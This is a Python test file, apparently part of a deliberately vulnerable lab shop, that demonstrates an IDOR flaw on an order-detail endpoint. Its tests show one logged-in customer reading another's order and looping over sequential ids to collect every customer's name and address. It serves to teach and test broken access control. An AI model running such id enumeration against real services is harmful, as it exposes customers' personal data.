"""Scenario 03 - A01 Broken Access Control (IDOR) on order detail.

GET /api/orders/<id> requires a login but never checks ownership, so any
authenticated customer can read any order by changing the id. These tests prove
the exploit works and that the flaw is specifically the missing ownership check
on the detail endpoint (the order *list* is still correctly scoped).
"""

import unittest

from stack import Stack, start_all

SHOP = Stack("s03", LISTEN_PORT="18094")
ANNA = ("anna@example.com", "sonnenschein1")
BEN = ("ben@example.com", "fussball2024")


def setUpModule():
    start_all([SHOP])


class ScenarioA01Test(unittest.TestCase):
    def test_other_customers_order_is_readable(self):
        # Order 1001 belongs to Anna. Ben reads it in full, including her name
        # and shipping address.
        ben = SHOP.client(*BEN)
        response = ben.get("/api/orders/1001")
        self.assertEqual(response.status, 200)
        order = response.json["order"]
        self.assertEqual(order["ship_name"], "Anna Beispiel")
        self.assertIn("Lichtgasse", order["ship_address"])
        self.assertTrue(order["items"])

    def test_sequential_ids_let_one_account_read_every_order(self):
        ben = SHOP.client(*BEN)
        names = set()
        for order_id in range(1001, 1006):
            response = ben.get(f"/api/orders/{order_id}")
            self.assertEqual(response.status, 200, order_id)
            names.add(response.json["order"]["ship_name"])
        # Ben (one account) has harvested the names on every seed order.
        self.assertEqual(names, {"Anna Beispiel", "Ben Muster", "Clara Probe", "David Test"})

    def test_a_login_is_still_required(self):
        # The flaw is horizontal (any user reads any order), not open to the
        # public: without a session the endpoint still refuses.
        self.assertEqual(SHOP.request("GET", "/api/orders/1001").status, 401)

    def test_order_list_is_still_scoped_to_the_owner(self):
        # Only the detail endpoint is broken; the list still shows own orders.
        own = SHOP.client(*ANNA).get("/api/orders").json["orders"]
        self.assertEqual({o["id"] for o in own}, {1001, 1005})


if __name__ == "__main__":
    unittest.main()
